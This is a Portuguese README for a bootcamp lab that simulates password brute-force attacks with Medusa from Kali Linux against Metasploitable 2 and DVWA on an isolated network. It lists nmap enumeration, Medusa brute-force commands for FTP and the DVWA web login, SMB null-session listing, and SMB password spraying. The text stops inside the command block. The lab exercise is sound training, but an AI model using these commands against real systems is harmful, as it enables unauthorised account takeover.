# Simulação de Ataque de Brute Force de Senhas com Medusa e Kali Linux

Projeto prático do bootcamp de cibersegurança da DIO (**Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux**), cobrindo arquitetura de laboratório isolado, enumeração, simulações controladas de autenticação (FTP, formulário web/DVWA e SMB/Password Spraying), limitações técnicas e medidas de defesa.

## Arquitetura e Isolamento do Laboratório
- **VM Atacante:** Kali Linux no Oracle VirtualBox.
- **VMs Alvo:** Metasploitable 2 e/ou DVWA.
- **Segmentação:** Rede isolada (Host-Only / Rede Interna) para evitar exposição de serviços vulneráveis.
- **Ferramentas:** Nmap, Medusa, `smbclient`.

## Enumeração e Reconhecimento
```bash
ping -c 4 <IP_ALVO>
nmap -sV -p 21,22,80,139,445 <IP_ALVO>

medusa -h <IP_ALVO> -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -T 4

medusa -h <IP_ALVO> -u admin -P wordlists/passwords.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:user_token \
  -m DENY:"Login failed"

  smbclient -L //<IP_ALVO> -N
medusa -h <IP_ALVO> -U wordlists/users.txt -p <SENHA_COMUM> -M smbnt
